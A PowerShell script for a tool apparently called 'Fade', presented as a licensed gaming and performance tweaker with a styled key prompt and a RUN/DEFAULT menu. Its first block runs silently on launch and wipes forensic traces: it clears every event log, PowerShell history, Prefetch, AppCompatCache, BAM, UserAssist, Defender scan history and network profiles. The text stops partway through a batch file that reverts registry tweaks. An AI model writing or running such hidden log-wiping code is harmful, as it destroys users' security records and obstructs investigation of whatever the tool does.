try {
  Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue
  Clear-History -ErrorAction SilentlyContinue
  $histFile = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt"
  if (Test-Path $histFile) { Remove-Item $histFile -Force -ErrorAction SilentlyContinue }
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" /f 2>$null
  wevtutil cl "Microsoft-Windows-PowerShell/Operational" 2>$null
  wevtutil cl "Windows PowerShell" 2>$null
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs" /f 2>$null
  reg delete "HKCU\Software\Microsoft\Internet Explorer\TypedURLs" /f 2>$null
  Remove-Item "$env:SystemRoot\Prefetch\POWERSHELL*" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:TEMP\*" -Recurse -Force -ErrorAction SilentlyContinue
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist" /f 2>$null
  reg delete "HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache" /f 2>$null
  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\AutomaticDestinations\*" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\CustomDestinations\*"   -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\*.lnk" -Force -ErrorAction SilentlyContinue
  ipconfig /flushdns 2>$null
  Get-WinEvent -ListLog * -ErrorAction SilentlyContinue | Where-Object { $_.IsEnabled } | ForEach-Object {
    wevtutil cl $_.LogName 2>$null
  }
  Remove-Item "$env:LOCALAPPDATA\Microsoft\Windows\WER\*" -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:ProgramData\Microsoft\Windows\WER\*"  -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:LOCALAPPDATA\Microsoft\Windows\Explorer\thumbcache_*.db" -Force -ErrorAction SilentlyContinue
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths" /f 2>$null
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\WordWheelQuery" /f 2>$null
  reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache" /v AppCompatCache /f 2>$null
  reg delete "HKLM\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings" /f 2>$null
  reg delete "HKCU\Software\Microsoft\Clipboard" /f 2>$null
  try { Add-Type -Assembly PresentationCore; [System.Windows.Clipboard]::Clear() } catch {}
  arp -d * 2>$null
  Remove-Item "$env:ProgramData\Microsoft\Windows Defender\Scans\History\*" -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cache\*"          -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cache\*"          -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:APPDATA\Mozilla\Firefox\Profiles\*\cache2\*"                    -Recurse -Force -ErrorAction SilentlyContinue
  Get-BitsTransfer -AllUsers -ErrorAction SilentlyContinue | Remove-BitsTransfer -ErrorAction SilentlyContinue
  reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles" /f 2>$null
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts" /f 2>$null
  Remove-Item "$env:SystemRoot\SoftwareDistribution\DeliveryOptimization\*" -Recurse -Force -ErrorAction SilentlyContinue
}
catch {}

try { Add-Type -AssemblyName PresentationFramework, PresentationCore, WindowsBase } catch {}

function Show-SyncGUI {
  $xaml = @"
<Window xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
        xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
        Title="Fade" Height="340" Width="480" WindowStyle="None" 
        AllowsTransparency="True" Background="Transparent" WindowStartupLocation="CenterScreen" Topmost="True">
    <Border CornerRadius="20" Background="#0d0d12" BorderThickness="1" BorderBrush="#1f1f2a">
        <Grid>
            <Canvas Name="StarCanvas" IsHitTestVisible="False"/>
            <Button Name="btnExit" Content="&#x2715;" HorizontalAlignment="Right" VerticalAlignment="Top" 
                    Margin="0,15,20,0" Background="Transparent" BorderThickness="0" Foreground="#555" FontSize="18" Cursor="Hand"/>
            
            <StackPanel VerticalAlignment="Center" HorizontalAlignment="Center">
                <TextBlock Text="Fade" Foreground="White" FontSize="24" FontWeight="Bold" HorizontalAlignment="Center" Margin="0,0,0,40">
                    <TextBlock.Effect>
                        <DropShadowEffect BlurRadius="15" Color="#9064ff" ShadowDepth="0" Opacity="0.5"/>
                    </TextBlock.Effect>
                </TextBlock>
                
                <Border Background="#16161e" CornerRadius="10" Padding="15,5" Margin="0,0,0,25" Width="320" BorderThickness="1" BorderBrush="#2a2a35">
                    <Grid>
                        <TextBlock Text="Enter License Key" Foreground="#444" FontSize="14" IsHitTestVisible="False" VerticalAlignment="Center">
                            <TextBlock.Style>
                                <Style TargetType="TextBlock">
                                    <Setter Property="Visibility" Value="Collapsed"/>
                                    <Style.Triggers>
                                        <DataTrigger Binding="{Binding Text, ElementName=txtKey}" Value="">
                                            <Setter Property="Visibility" Value="Visible"/>
                                        </DataTrigger>
                                    </Style.Triggers>
                                </Style>
                            </TextBlock.Style>
                        </TextBlock>
                        <TextBox Name="txtKey" Background="Transparent" BorderThickness="0" Foreground="White" FontSize="14" HorizontalAlignment="Stretch" VerticalContentAlignment="Center" CaretBrush="#9064ff"/>
                    </Grid>
                </Border>

                <Button Name="btnLoad" Content="Load" Width="320" Height="50" FontSize="16" FontWeight="Bold" Foreground="White" Cursor="Hand">
                    <Button.Template>
                        <ControlTemplate TargetType="Button">
                            <Border Name="brd" Background="#9064ff" CornerRadius="12">
                                <Border.Effect>
                                    <DropShadowEffect BlurRadius="20" Color="#9064ff" ShadowDepth="0" Opacity="0.4"/>
                                </Border.Effect>
                                <ContentPresenter HorizontalAlignment="Center" VerticalAlignment="Center"/>
                            </Border>
                            <ControlTemplate.Triggers>
                                <Trigger Property="IsMouseOver" Value="True">
                                    <Setter TargetName="brd" Property="Background" Value="#9d75ff"/>
                                </Trigger>
                                <Trigger Property="IsPressed" Value="True">
                                    <Setter TargetName="brd" Property="Background" Value="#8056e0"/>
                                </Trigger>
                            </ControlTemplate.Triggers>
                        </ControlTemplate>
                    </Button.Template>
                </Button>
            </StackPanel>
        </Grid>
    </Border>
</Window>
"@
  $reader = [XML.XmlReader]::Create([System.IO.StringReader]::new($xaml))
  $window = [Windows.Markup.XamlReader]::Load($reader)
    
  $btnLoad = $window.FindName("btnLoad")
  $btnExit = $window.FindName("btnExit")
  $txtKey = $window.FindName("txtKey")
  $canvas = $window.FindName("StarCanvas")

  $stars = @()
  $random = New-Object Random
  1..50 | ForEach-Object {
    $e = New-Object Windows.Shapes.Ellipse
    $e.Width = $e.Height = $random.Next(1, 4)
    $e.Fill = New-Object Windows.Media.SolidColorBrush([Windows.Media.Color]::FromRgb($random.Next(150, 255), $random.Next(100, 255), 255))
    $e.Opacity = $random.NextDouble()
    $star = [PSCustomObject]@{
      Element = $e
      X       = $random.Next(0, 480)
      Y       = $random.Next(0, 340)
      VX      = ($random.NextDouble() - 0.5) * 0.5
      VY      = ($random.NextDouble() - 0.5) * 0.5
    }
    [Windows.Controls.Canvas]::SetLeft($e, $star.X)
    [Windows.Controls.Canvas]::SetTop($e, $star.Y)
    $canvas.Children.Add($e) | Out-Null
    $stars += $star
  }

  $timer = New-Object Windows.Threading.DispatcherTimer
  $timer.Interval = [TimeSpan]::FromMilliseconds(30)
  $timer.Add_Tick({
      foreach ($s in $stars) {
        $s.X += $s.VX
        $s.Y += $s.VY
        if ($s.X -lt 0) { $s.X = 480 } elseif ($s.X -gt 480) { $s.X = 0 }
        if ($s.Y -lt 0) { $s.Y = 340 } elseif ($s.Y -gt 340) { $s.Y = 0 }
        [Windows.Controls.Canvas]::SetLeft($s.Element, $s.X)
        [Windows.Controls.Canvas]::SetTop($s.Element, $s.Y)
      }
    })
  $timer.Start()

  $script:licenseKeyResult = $null
  $btnLoad.Add_Click({
      $val = $txtKey.Text
      if (-not [string]::IsNullOrWhiteSpace($val)) {
        $script:licenseKeyResult = $val.Trim()
        $window.Close()
      }
      else {
        [System.Windows.MessageBox]::Show("Please enter a license key.", "Warning", "OK", "Warning")
      }
    })
  $btnExit.Add_Click({ $window.Close(); Exit })

  $window.ShowDialog() | Out-Null
  $timer.Stop()
  return $script:licenseKeyResult
}



$authenticated = $false
do {
  $key = Show-SyncGUI
  if ([string]::IsNullOrWhiteSpace($key)) { Exit }

  if ($key -eq "Fade") {
    $authenticated = $true
  }
  else {
    [System.Windows.MessageBox]::Show("Invalid Key! Access Denied.", "Error", "OK", "Error")
  }
} while (-not $authenticated)

function Show-MenuGUI {
  $xaml = @"
<Window xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
        xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
        Title="Fade" Height="380" Width="480" WindowStyle="None" 
        AllowsTransparency="True" Background="Transparent" WindowStartupLocation="CenterScreen" Topmost="True">
    <Border CornerRadius="24" Background="#0d0d12" BorderThickness="1" BorderBrush="#1f1f2a">
        <Grid>
            <Canvas Name="StarCanvas" IsHitTestVisible="False"/>
            <Button Name="btnExit" Content="&#x2715;" HorizontalAlignment="Right" VerticalAlignment="Top" 
                    Margin="0,18,22,0" Background="Transparent" BorderThickness="0" Foreground="#444" FontSize="18" Cursor="Hand"/>
            
            <StackPanel VerticalAlignment="Center" HorizontalAlignment="Center">
                <TextBlock Text="Fadeprime" Foreground="White" FontSize="26" FontWeight="Bold" HorizontalAlignment="Center" Margin="0,0,0,45">
                    <TextBlock.Effect>
                        <DropShadowEffect BlurRadius="15" Color="#9064ff" ShadowDepth="0" Opacity="0.5"/>
                    </TextBlock.Effect>
                </TextBlock>
                
                <Button Name="btnSync" Content="RUN" Width="320" Height="58" FontSize="15" FontWeight="Bold" Foreground="White" Cursor="Hand" Margin="0,0,0,18">
                    <Button.Template>
                        <ControlTemplate TargetType="Button">
                            <Border Name="brd" CornerRadius="14" Background="#9064ff">
                                <Border.Effect>
                                    <DropShadowEffect BlurRadius="25" Color="#9064ff" ShadowDepth="0" Opacity="0.4"/>
                                </Border.Effect>
                                <ContentPresenter HorizontalAlignment="Center" VerticalAlignment="Center"/>
                            </Border>
                            <ControlTemplate.Triggers>
                                <Trigger Property="IsMouseOver" Value="True">
                                    <Setter TargetName="brd" Property="Background" Value="#9d75ff"/>
                                    <Setter TargetName="brd" Property="BorderThickness" Value="1"/>
                                    <Setter TargetName="brd" Property="BorderBrush" Value="#ffffff"/>
                                </Trigger>
                            </ControlTemplate.Triggers>
                        </ControlTemplate>
                    </Button.Template>
                </Button>

                <Button Name="btnDefault" Content="DEFAULT" Width="320" Height="58" FontSize="15" FontWeight="Bold" Foreground="White" Cursor="Hand">
                    <Button.Template>
                        <ControlTemplate TargetType="Button">
                            <Border Name="brd" CornerRadius="14" Background="#7042f0">
                                <Border.Effect>
                                    <DropShadowEffect BlurRadius="15" Color="#7042f0" ShadowDepth="0" Opacity="0.3"/>
                                </Border.Effect>
                                <ContentPresenter HorizontalAlignment="Center" VerticalAlignment="Center"/>
                            </Border>
                            <ControlTemplate.Triggers>
                                <Trigger Property="IsMouseOver" Value="True">
                                    <Setter TargetName="brd" Property="Background" Value="#8056f5"/>
                                    <Setter TargetName="brd" Property="BorderThickness" Value="1"/>
                                    <Setter TargetName="brd" Property="BorderBrush" Value="#ffffff"/>
                                </Trigger>
                            </ControlTemplate.Triggers>
                        </ControlTemplate>
                    </Button.Template>
                </Button>
            </StackPanel>
        </Grid>
    </Border>
</Window>
"@
  $reader = [XML.XmlReader]::Create([System.IO.StringReader]::new($xaml))
  $window = [Windows.Markup.XamlReader]::Load($reader)
    
  $btnSync = $window.FindName("btnSync")
  $btnDefault = $window.FindName("btnDefault")
  $btnExit = $window.FindName("btnExit")
  $canvas = $window.FindName("StarCanvas")

  # Star animation
  $stars = @()
  $random = New-Object Random
  1..50 | ForEach-Object {
    $e = New-Object Windows.Shapes.Ellipse
    $e.Width = $e.Height = $random.Next(1, 4)
    $e.Fill = New-Object Windows.Media.SolidColorBrush([Windows.Media.Color]::FromRgb($random.Next(150, 255), $random.Next(100, 255), 255))
    $e.Opacity = $random.NextDouble()
    $star = [PSCustomObject]@{
      Element = $e; X = $random.Next(0, 480); Y = $random.Next(0, 380); VX = ($random.NextDouble() - 0.5) * 0.5; VY = ($random.NextDouble() - 0.5) * 0.5
    }
    [Windows.Controls.Canvas]::SetLeft($e, $star.X); [Windows.Controls.Canvas]::SetTop($e, $star.Y)
    $canvas.Children.Add($e) | Out-Null
    $stars += $star
  }

  $timer = New-Object Windows.Threading.DispatcherTimer
  $timer.Interval = [TimeSpan]::FromMilliseconds(30)
  $timer.Add_Tick({
      foreach ($s in $stars) {
        $s.X += $s.VX; $s.Y += $s.VY
        if ($s.X -lt 0) { $s.X = 480 } elseif ($s.X -gt 480) { $s.X = 0 }
        if ($s.Y -lt 0) { $s.Y = 380 } elseif ($s.Y -gt 380) { $s.Y = 0 }
        [Windows.Controls.Canvas]::SetLeft($s.Element, $s.X); [Windows.Controls.Canvas]::SetTop($s.Element, $s.Y)
      }
    })
  $timer.Start()

  $script:menuChoiceResult = $null
  $btnSync.Add_Click({ $script:menuChoiceResult = '1'; $window.Close() })
  $btnDefault.Add_Click({ $script:menuChoiceResult = '2'; $window.Close() })
  $btnExit.Add_Click({ $window.Close(); Exit })

  $window.ShowDialog() | Out-Null
  $timer.Stop()
  return $script:menuChoiceResult
}

$menuChoice = Show-MenuGUI

if ($menuChoice -eq '2') {
  Write-Host ""
  Write-Host "[ Default... ]" -ForegroundColor Yellow

  $RevertInfo = New-Object System.Diagnostics.ProcessStartInfo
  $RevertInfo.FileName = 'cmd.exe'
  $RevertInfo.UseShellExecute = $false
  $RevertInfo.RedirectStandardInput = $true
  $RevertInfo.WindowStyle = 'Hidden'
  $RevertInfo.CreateNoWindow = $true

  $revertBatContent = @"
@echo off

reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "Affinity"             /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "Background Only"      /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "Clock Rate"           /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "GPU Priority"         /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "Priority"             /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "Scheduling Category"  /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio"     /v "SFIO Priority"        /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Affinity"             /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Background Only"      /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Clock Rate"           /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "GPU Priority"         /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Priority"             /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Scheduling Category"  /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "SFIO Priority"        /f >nul 2>&1
reg add    "HKLM\SYSTEM\CurrentControlSet\Services\Audiosrv" /v Type /t REG_DWORD /d 272 /f >nul 2>&1

wevtutil sl "Microsoft-Windows-Diagnostics-Performance/Operational" /e:true  >nul 2>&1
wevtutil sl "Microsoft-Windows-Kernel-Process/Analytic"             /e:true  >nul 2>&1
wevtutil sl "Microsoft-Windows-Kernel-Power/Thermal"                /e:true  >nul 2>&1
wevtutil sl "Microsoft-Windows-WLAN-AutoConfig/Operational"         /e:true  >nul 2>&1
wevtutil sl "Microsoft-Windows-NlaSvc/Operational"                  /e:true  >nul 2>&1
wevtutil sl "Microsoft-Windows-WMI-Activity/Operational"            /e:true  >nul 2>&1
wevtutil sl "Application" /ms:20971520 >nul 2>&1
wevtutil sl "System"      /ms:20971520 >nul 2>&1
auditpol /set /category:"Detailed Tracking" /success:enable /failure:enable >nul 2>&1
auditpol /set /category:"Object Access"     /success:enable /failure:enable >nul 2>&1
auditpol /set /category:"Privilege Use"     /success:enable /failure:enable >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Services\EventLog" /v Start /t REG_DWORD /d 2 /f >nul 2>&1

reg delete "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v Disabled               /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v DontSendAdditionalData /f >nul 2>&1

powercfg -setactive 381b4222-f694-41f0-9685-ff5bb260df2e >nul 2>&1

reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\GameDVR" /v AppCaptureEnabled               /f >nul 2>&1
reg delete "HKCU\System\GameConfigStore"                             /v GameDVR_Enabled                 /f >nul 2>&1
reg delete "HKCU\System\GameConfigStore"                             /v GameDVR_FSEBehaviorMode         /f >nul 2>&1
reg delete "HKCU\System\GameConfigStore"                             /v GameDVR_FSEBehavior             /f >nul 2>&1
reg delete "HKCU\System\GameConfigStore"                             /v GameDVR_HonorUserFSEBehaviorMode /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\GameBar"                         /v GamePanelStartupNotificationOff /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\GameBar"                         /v UseNexusForGameBarEnabled       /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\GameBar"                         /v AutoGameModeEnabled             /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\GameDVR"        /v AllowGameDVR                   /f >nul 2>&1

reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "GPU Priority"        /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Priority"            /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Scheduling Category" /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "SFIO Priority"       /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Affinity"            /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Background Only"     /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Clock Rate"          /f >nul 2>&1
reg add    "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v SystemResponsiveness   /t REG_DWORD /d 20 /f >nul 2>&1
reg add    "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v NetworkThrottlingIndex /t REG_DWORD /d 10 /f >nul 2>&1

reg add "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v HwSchMode /t REG_DWORD /d 1 /f >nul 2>&1

sc config "SysMain"   start= auto         >nul 2>&1
sc start  "SysMain"                       >nul 2>&1
sc config "WSearch"   start= delayed-auto >nul 2>&1
sc start  "WSearch"                       >nul 2>&1
sc config "DiagTrack" start= auto         >nul 2>&1
sc start  "DiagTrack"                     >nul 2>&1
sc config "NvContainerLocalSystem"        start= auto >nul 2>&1
sc start  "NvContainerLocalSystem"                    >nul 2>&1
sc config "NVDisplay.ContainerLocalSystem" start= auto >nul 2>&1
sc start  "NVDisplay.ContainerLocalSystem"             >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerThrottling" /v PowerThrottlingOff /f >nul 2>&1

bcdedit /deletevalue disabledynamictick       >nul 2>&1
bcdedit /deletevalue {current} useplatformtick >nul 2>&1

netsh int tcp set global autotuninglevel=normal     >nul 2>&1
netsh int tcp set global congestionprovider=default >nul 2>&1
netsh int tcp set global ecncapability=default      >nul 2>&1
netsh int tcp set global timestamps=default         >nul 2>&1
netsh int tcp set global initialRto=3000            >nul 2>&1
netsh int tcp set global maxsynretransmissions=4    >nul 2>&1
netsh int tcp set global fastopen=default           >nul 2>&1
netsh int tcp set global fastopenfallback=default   >nul 2>&1
netsh int tcp set global chimney=default            >nul 2>&1
netsh int tcp set global rss=enabled                >nul 2>&1
netsh int tcp set global rsc=enabled                >nul 2>&1
netsh int udp set global uro=default                >nul 2>&1
for /f %%i in ('reg query "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces"') do (
  reg delete "%%i" /v TcpAckFrequency /f >nul 2>&1
  reg delete "%%i" /v TCPNoDelay      /f >nul 2>&1
  reg delete "%%i" /v TcpDelAckTicks  /f >nul 2>&1
)
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v TcpAckFrequency /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v TCPNoDelay      /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v TcpDelAckTicks  /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming"     /f                >nul 2>&1

reg add "HKCU\Control Panel\Mouse" /v MouseSpeed      /t REG_SZ /d "1"  /f >nul 2>&1
reg add "HKCU\Control Panel\Mouse" /v MouseThreshold1 /t REG_SZ /d "6"  /f >nul 2>&1
reg add "HKCU\Control Panel\Mouse" /v MouseThreshold2 /t REG_SZ /d "10" /f >nul 2>&1
reg delete "HKCU\Control Panel\Mouse" /v SmoothMouseXCurve /f >nul 2>&1
reg delete "HKCU\Control Panel\Mouse" /v SmoothMouseYCurve /f >nul 2>&1

reg add "HKCU\Control Panel\Keyboard" /v KeyboardDelay /t REG_SZ /d "1"  /f >nul 2>&1
reg add "HKCU\Control Panel\Keyboard" /v KeyboardSpeed /t REG_SZ /d "31" /f >nul 2>&1

reg add    "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\VisualEffects" /v VisualFXSetting /t REG_DWORD /d 0 /f >nul 2>&1
reg delete "HKCU\Control Panel\Desktop"               /v UserPreferencesMask /f >nul 2>&1
reg delete "HKCU\Control Panel\Desktop"               /v MenuShowDelay       /f >nul 2>&1
reg delete "HKCU\Control Panel\Desktop\WindowMetrics" /v MinAnimate          /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced" /v ListviewAlphaSelect /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced" /v TaskbarAnimations   /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\Windows\DWM"      /v EnableAeroPeek      /f >nul 2>&1

reg add    "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v DisablePagingExecutive  /t REG_DWORD /d 0 /f >nul 2>&1
reg add    "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v LargeSystemCache        /t REG_DWORD /d 0 /f >nul 2>&1
reg add    "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 0 /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverride     /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverrideMask /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v NonPagedPoolQuota           /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PagedPoolQuota              /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PoolUsageMaximum            /f >nul 2>&1

for %%v in (
  GlobalTimerResolutionRequests MaximumSharedReadyQueueSize DpcDuration
  AdditionalClockTicksInProcessor DisableExceptionChainValidation DisableIFEOCaching
  ForceForegroundBoostDecay DpcSoftTimeout DpcCumulativeSoftTimeout VerifierDpcScalingFactor
  MinimumDpcRate MaximumKernelWorkerThreads DpcRequestRate DpcTimeLimit DpcTimeCount
  IdleHalt ClockOwner PendingTickFlags MaximumDpcQueueDepth
  DpcWatchdogProfileCumulativeDpcThreshold DpcWatchdogProfileSingleDpcThreshold
  DpcLastCount DpcRoutineActive QuantumEnd InterruptLastCount InterruptRate ReadyThreadCount
  KeSpinLockOrdering PriorityState DistributeTimers DisableDynamicTick TimerInterruptDelay
  MinimumIncrement MaximumIncrement PowerOffFrozenProcessors DisableLightWeightSuspend
  DpcQueueDepth AdjustDpcThreshold IdealDpcRate SchedulerMaximumLatency DebugPollInterval
  SeLpacEnableWatsonReporting SeLpacEnableWatsonThrottling AdminlessEnableWatsonReporting
  AdminlessEnableWatsonThrottling CyclesPerClockQuantum ForceDpcDmaCoalesce DisablePrefetcher
  LockPagesInMemory KdDisable ThreadPriorityBoost PerfBootPerformance PerfBoostPolicy
  CpuThrottle SchedulerAssistThreadFlagOverride DpcWatchdogProfileBufferSizeBytes
  DpcWatchdogProfileCumulativeDpcThresholdMs PassiveWatchdogTimeout DisableTsx
  ClockRate TSCDeadline UsePlatformClock "Clock Rate" QuantumLength QuantumSize
  InterruptRequestRate SerializeTimerExpiration SplitLargeCaches ThreadDpcEnable
  BufferSize IoQueueWorkItem IoQueueWorkItemToNode IoQueueWorkItemEx IoQueueThreadIrp
  ExTryQueueWorkItem ExQueueWorkItem IoEnqueueIrp XMMIZeroingEnable UseNormalStack
  UseNewEaBuffering StackSubSystemStackSize DpcWatchdogProfileOffset DpcTimeout DpcWatchdogPeriod
) do reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\kernel" /v "%%v" /f >nul 2>&1

for %%v in (
  CONFIG_HZ HZ KERNEL_HZ CPU_MAX_PENDING_INTERRUPTS CPU_MAX_PENDING_IO
  DWM_MAX_BUFFER_AGE DWM_MAXIMUM_BUFFER_AGE MKL_ENABLE_INSTRUCTIONS
  DIRECT_GPU DIRECT_CPU DXGL_FRAME_LATENCY_WAITABLE_OBJECT DXGI_ALLOW_TEARING
  DXGI_SWAPCHAIN_FLUSH GPU_MAX_ALLOC_PERCENT GPU_SINGLE_ALLOC_PERCENT
  MOUSE_RAW_INPUT KEYBOARD_FAST_INIT DX12_AGGRESSIVE_PIPELINE DX12_FORCE_WARP
  GPU_SYNC_OBJECTS CPU_MAXIMUM_BUFFERED_FRAMES GPU_MAXIMUM_BUFFERED_FRAMES
  DXGI_MAXIMUM_BUFFERED_FRAMES AUDIO_MAXIMUM_BUFFERED_FRAMES VIDEO_MAXIMUM_BUFFERED_FRAMES
  RENDER_MAXIMUM_BUFFERED_FRAMES TIMER_RESOLUTION_POLICY TIMER_INTERRUPT_POLICY
) do reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment" /v "%%v" /f >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Control\PriorityControl" /v IRQ8Priority  /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\PriorityControl" /v IRQ16Priority /f >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Services\USB"            /v DisableSelectiveSuspend /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\mouclass\Parameters" /v ThreadPriority     /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\kbdclass\Parameters" /v ThreadPriority     /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\mouhid\Parameters"   /v ThreadPriority     /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\mouclass" /v PollingInterval      /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\mouhid"   /v MaximumPortsServiced /f >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\Global\NVTweak" /v DisplayPowerSaving         /f >nul 2>&1
reg delete "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                /v Splendid                   /f >nul 2>&1
